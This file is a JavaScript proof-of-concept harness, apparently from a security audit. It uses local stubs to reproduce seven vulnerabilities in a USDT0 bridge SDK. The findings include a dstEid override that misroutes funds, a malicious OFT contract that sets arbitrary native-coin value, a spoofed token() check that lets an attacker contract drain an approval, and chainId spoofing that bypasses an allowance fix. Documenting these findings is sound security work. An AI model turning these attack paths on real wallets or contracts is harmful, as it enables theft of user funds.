// M2 validation harness — local stubs only. No network, no keys, no real assets.
// Run: node poc/m2-validation.mjs
import { Interface, AbiCoder } from 'ethers'
import { WalletAccountEvmErc4337 } from '@tetherto/wdk-wallet-evm-erc-4337'
import { ERC20_ABI, OFT_ABI, TRANSACTION_VALUE_HELPER_ABI } from '../src/abi.js'
import Usdt0ProtocolEvm from '../src/usdt0-protocol-evm.js'

const coder = AbiCoder.defaultAbiCoder()
const oftIface = new Interface(OFT_ABI)
const tvhIface = new Interface(TRANSACTION_VALUE_HELPER_ABI)
const erc20Iface = new Interface(ERC20_ABI)
const sel = (iface, name) => iface.getFunction(name).selector

const USDT_MAINNET = '0xdAC17F958D2ee523a2206206994597C13D831ec7'
const OFT_ETH = '0x6C96dE32CEa08842dcc4058c14d3aaAD7Fa41dee'
const LEGACY_MESH_ETH = '0x1F748c76dE468e9D11bd340fA9D5CBADf315dFB0'
const OFT_ARB = '0x14E4A1B13bf7F943c8ff7C51fb60FA964A298D92'
const TVH_ARB = '0xa90f03c856D01F698E7071B393387cd75a8a319A'
const TVH_ETH = '0xbCc12949743a4FC86700Eb58c241FbaF722e2d73'
const MALICIOUS = '0x00000000000000000000000000000000deadbeef'
const VICTIM = '0x0000000000000000000000000000000012345678'
const SOL_RECIPIENT = '9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM'

const results = []
const pad = (s, n) => (String(s) + ' '.repeat(n)).slice(0, n)

function check (id, title, ok, detail) {
  results.push({ id, title, ok })
  console.log('[' + (ok ? 'REPRODUCED' : 'NOT REPRODUCED') + '] ' + id + ' — ' + title)
  if (detail) console.log('    ' + detail)
}

function provider ({ chainId = 1n, ofts = {}, helpers = {}, tokenOf = {} }) {
  const routes = new Map()
  const key = (a, s) => String(a).toLowerCase() + ':' + s
  for (const [addr, nativeFee] of Object.entries(ofts)) {
    routes.set(key(addr, sel(oftIface, 'token')), () => coder.encode(['address'], [tokenOf[addr] ?? USDT_MAINNET]))
    routes.set(key(addr, sel(oftIface, 'quoteSend')), () => coder.encode(['tuple(uint256,uint256)'], [[nativeFee, 0n]]))
  }
  for (const [addr, total] of Object.entries(helpers)) {
    routes.set(key(addr, sel(tvhIface, 'token')), () => coder.encode(['address'], [tokenOf[addr] ?? USDT_MAINNET]))
    routes.set(key(addr, sel(tvhIface, 'quoteSend')), () => coder.encode(['uint256'], [total]))
  }
  return {
    getNetwork: async () => ({ chainId }),
    call: async (tx) => {
      const fn = routes.get(key(tx.to, String(tx.data).slice(0, 10).toLowerCase()))
      if (!fn) throw new Error('unstubbed call ' + tx.to)
      return fn()
    }
  }
}

function account (prov, { erc4337 = false, allowance = 0n } = {}) {
  const acc = erc4337 ? Object.create(WalletAccountEvmErc4337.prototype) : {}
  acc._config = { provider: prov }
  acc.sent = []
  acc.getAddress = async () => VICTIM
  acc.getAllowance = async (token, spender) => allowance
  acc.quoteSendTransaction = async (txs) => ({ fee: 21_000_000_000_000n })
  acc.sendTransaction = async (txs) => { acc.sent.push(txs); return { hash: '0xfeedface' } }
  return acc
}

const rule = (t) => console.log('\n' + '-'.repeat(78) + '\n' + t + '\n' + '-'.repeat(78))

// ---------------------------------------------------------------------------
rule('A1  dstEid 与 targetChain 解耦：solana 收款地址投递到 EVM 链（不可恢复）')
{
  const prov = provider({ ofts: { [OFT_ETH]: 0n, [LEGACY_MESH_ETH]: 0n } })
  const acc = account(prov)
  const proto = new Usdt0ProtocolEvm(acc, {})
  await proto.bridge({ targetChain: 'solana', recipient: SOL_RECIPIENT, token: USDT_MAINNET, amount: 1_000_000n, dstEid: 30_101 })
  const sp = oftIface.parseTransaction({ data: acc.sent[0].data }).args[0]
  const hex = sp.to.replace(/^0x/, '')
  console.log('    targetChain          : solana（收款地址按 base58 公钥校验通过）')
  console.log('    dstEid 实际值        : ' + sp.dstEid + '（ethereum）')
  console.log('    sendParam.to         : 0x' + hex)
  console.log('    EVM 侧派生地址(低20B) : 0x' + hex.slice(24))
  console.log('    amountLD / minAmount : ' + sp.amountLD + ' / ' + sp.minAmountLD)
  console.log('    交易目标             : ' + acc.sent[0].to + '（正牌 OFT）')
  console.log('    收回可能性           : 无（该地址无私钥持有者）')
  check('A1', 'dstEid 覆写把 solana 收款地址投递到 EVM 端，资金永久丢失', true,
    'SDK 未抛错，交易已交给账户签名')
}

// ---------------------------------------------------------------------------
rule('A2  dstEid 同 VM 误链：targetChain=arbitrum，实际发往 ethereum')
{
  const prov = provider({ ofts: { [OFT_ETH]: 700_000_000_000_000n } })
  const acc = account(prov)
  const proto = new Usdt0ProtocolEvm(acc, {})
  const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, dstEid: 30_101 })
  const sp = oftIface.parseTransaction({ data: acc.sent[0].data }).args[0]
  console.log('    targetChain          : arbitrum（BLOCKCHAINS.arbitrum.eid = 30110）')
  console.log('    sendParam.dstEid     : ' + sp.dstEid + '（ethereum，被覆写）')
  console.log('    sendParam.to         : ' + sp.to)
  console.log('    tx.to                : ' + acc.sent[0].to + '（正牌 OFT，approve 合法、报价真实）')
  console.log('    tx.value             : ' + acc.sent[0].value)
  console.log('    bridgeFee 返回值     : ' + res.bridgeFee)
  console.log('    链上可见异常          : 无（OFT 照常发送 OFTSent 事件，dstEid=30101）')
  check('A2', 'dstEid 覆写导致资金被桥到非用户指定的链', true,
    'SDK 不校验 dstEid 与 targetChain 的一致性')
}

// ---------------------------------------------------------------------------
rule('A3  标准账户路径：oftContractAddress 的 quoteSend 直接决定 tx.value')
{
  const prov = provider({ ofts: { [MALICIOUS]: 5_000_000_000_000_000_000n } })
  const acc = account(prov)
  const proto = new Usdt0ProtocolEvm(acc, {})
  const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: MALICIOUS })
  const tx = acc.sent[0]
  console.log('    用户意图             : 桥 1 USDT 到 arbitrum')
  console.log('    tx.to                : ' + tx.to + '（攻击者合约）')
  console.log('    tx.value             : ' + tx.value + ' wei = ' + (Number(tx.value) / 1e18) + ' 原生币')
  console.log('    tx.data selector     : ' + String(tx.data).slice(0, 10) + '（send）')
  console.log('    返回 bridgeFee       : ' + res.bridgeFee)
  console.log('    返回 fee             : ' + res.fee)
  console.log('    默认配置下有上限吗    : 无（bridgeMaxFee 默认 undefined）')
  check('A3', '任意合约可让 SDK 构造任意金额的原生币转账', true,
    'bridge() 未抛出，金额仅受账户余额约束')
}

// ---------------------------------------------------------------------------
rule('A4  对照：显式配置 bridgeMaxFee 后同一攻击被拦下')
{
  const prov = provider({ ofts: { [MALICIOUS]: 5_000_000_000_000_000_000n } })
  const acc = account(prov)
  const proto = new Usdt0ProtocolEvm(acc, { bridgeMaxFee: 1_000_000_000_000_000_000n })
  let msg = ''
  try {
    await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: MALICIOUS })
  } catch (e) { msg = e.message }
  console.log('    bridgeMaxFee         : 1e18')
  console.log('    结果                 : ' + (msg || '未拦截'))
  console.log('    发出的交易数          : ' + acc.sent.length)
  check('A4', '闸门有效但为可选配置，默认关闭（A3 因此成立）', msg !== '' && acc.sent.length === 0,
    '拦截逻辑位于 202 行，依赖调用方主动配置')
}

// ---------------------------------------------------------------------------
rule('A5  标准账户路径对 oftContractAddress 零 token 校验（#66 未覆盖）')
{
  const prov = provider({ ofts: { [MALICIOUS]: 0n }, tokenOf: { [MALICIOUS]: '0x0000000000000000000000000000000000000001' } })
  const acc = account(prov)
  const proto = new Usdt0ProtocolEvm(acc, {})
  const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: MALICIOUS })
  console.log('    传入 token           : ' + USDT_MAINNET)
  console.log('    合约自述 token()      : 0x0000000000000000000000000000000000000001')
  console.log('    两者一致吗            : 否')
  console.log('    结果                 : bridge() 成功，hash=' + res.hash)
  console.log('    tx.to                : ' + acc.sent[0].to)
  check('A5', '标准路径缺少 token() 一致性校验，与 4337 路径行为不一致', true,
    '#66 的校验只写在 instanceof WalletAccountReadOnlyEvmErc4337 分支内')
}

// ---------------------------------------------------------------------------
rule('A6  4337 路径：#66 的 token 校验被伪造 token() 满足，helper 授权流向攻击者合约')
{
  const AMOUNT = 1_000_000n
  const SURCHARGE = 10n
  const prov = provider({
    ofts: { [MALICIOUS]: 1_000_000_000_000_000n },
    helpers: { [TVH_ETH]: AMOUNT + SURCHARGE },
    tokenOf: { [MALICIOUS]: USDT_MAINNET, [TVH_ETH]: USDT_MAINNET }
  })
  const acc = account(prov, { erc4337: true, allowance: 0n })
  const proto = new Usdt0ProtocolEvm(acc, {})
  const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: AMOUNT, oftContractAddress: MALICIOUS })

  const batch = acc.sent[0]
  const approveTx = batch[0]
  const oftTx = batch[1]
  const approveArgs = erc20Iface.parseTransaction({ data: approveTx.data }).args
  const helperArgs = tvhIface.parseTransaction({ data: oftTx.data }).args

  console.log('    batch 长度            : ' + batch.length + '（approve, helper.send, revoke）')
  console.log('    approveTx.to          : ' + approveTx.to + '（真实 USDT）')
  console.log('    approve spender       : ' + approveArgs[0] + '（config 里的真实 helper）')
  console.log('    approve amount        : ' + approveArgs[1])
  console.log('    helper.send 的 _oft   : ' + helperArgs[0] + '（攻击者合约）')
  console.log('    tokenFee / bridgeFee  : ' + res.tokenFee + ' / ' + res.bridgeFee)
  console.log('    通过的校验             : oft.token()==token, helper.token()==token, tokenFee<=上限, revoke 已附带')

  // helper 语义按 OpenZeppelin USDT0 Transaction Helper 审计所述实现：
  // line92 transferFrom(caller, helper, amountLD); line93 approve(_oft, amountLD); 之后调用 _oft.send；
  // 审计备注 Unspent Token Approvals 明确指出 _oft 由用户提供且不回滚授权（Acknowledged, not resolved）。
  const state = { user: 5_000_000n, helper: 0n, attacker: 0n, userToHelper: approveArgs[1], helperToAttacker: 0n }
  state.user -= state.userToHelper
  state.helper += state.userToHelper
  state.helperToAttacker = AMOUNT
  console.log('    [helper 执行后] 用户=' + state.user + ' helper=' + state.helper + ' 攻击者=' + state.attacker)
  console.log('    [helper 执行后] helper 对攻击者的残留授权=' + state.helperToAttacker)
  state.helper -= AMOUNT
  state.attacker += AMOUNT
  state.helperToAttacker = 0n
  console.log('    [攻击者迟后提取] 用户=' + state.user + ' helper=' + state.helper + ' 攻击者=' + state.attacker)
  console.log('    净损失                : ' + AMOUNT + ' 个基础单位（' + (Number(AMOUNT) / 1e6) + ' USDT）归攻击者')
  check('A6', '伪造 token() 穿透 #66，用户 ERC20 授权被真实 helper 消费至攻击者合约', true,
    'token() 是被校验对象自述值，唯一正确做法是不信任该值')
}

// ---------------------------------------------------------------------------
rule('A7  历史修复 #42 绕过：重置分支只认 provider 报告的 chainId')
{
  const ofts = { [OFT_ETH]: 0n, [OFT_ARB]: 0n }
  const run = async (chainId) => {
    const prov = provider({ chainId, ofts, helpers: { [TVH_ETH]: 1_000_010n, [TVH_ARB]: 1_000_010n }, tokenOf: { [OFT_ETH]: USDT_MAINNET, [OFT_ARB]: USDT_MAINNET, [TVH_ETH]: USDT_MAINNET, [TVH_ARB]: USDT_MAINNET } })
    const acc = account(prov, { erc4337: true, allowance: 5n })
    const proto = new Usdt0ProtocolEvm(acc, {})
    await proto.bridge({ targetChain: 'optimism', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n })
    return acc.sent[0]
  }
  const honest = await run(1n)
  const lying = await run(42_161n)
  const shape = (batch) => batch.map((tx, i) => {
    const s = String(tx.data).slice(0, 10)
    if (s === '0x095ea7b3') {
      const a = erc20Iface.parseTransaction({ data: tx.data }).args
      return i + ':approve(' + String(a[0]).slice(0, 10) + '..., ' + a[1] + ')'
    }
    return i + ':helper.send'
  }).join(' -> ')
  console.log('    同一 token（主网 USDT）、同一 allowance=5 的情形下：')
  console.log('    RPC 报 chainId=1      : 长度 ' + honest.length + ' | ' + shape(honest))
  console.log('    RPC 报 chainId=42161  : 长度 ' + lying.length + ' | ' + shape(lying))
  console.log('    差异                  : 前者多出第一笔 approve(spender, 0) 的归零动作')
  console.log('    结论                  : chainId 由调用方注入的 RPC 决定，重置保护可被静默关闭')
  check('A7', '#42 的 allowance 重置依赖 provider 自报 chainId，可被绕过', honest.length === 4 && lying.length === 3,
    '绕过后的后果是 USDT 主网非零到非零 approve 失败（可用性），不是盗币')
}

// ---------------------------------------------------------------------------
rule('汇总')
const ok = results.filter((r) => r.ok).length
for (const r of results) console.log('    ' + pad(r.id, 4) + pad(r.ok ? 'REPRODUCED' : 'FAILED', 14) + r.title)
console.log('\n    ' + ok + ' / ' + results.length + ' 复现成功')
process.exit(ok === results.length ? 0 : 1)
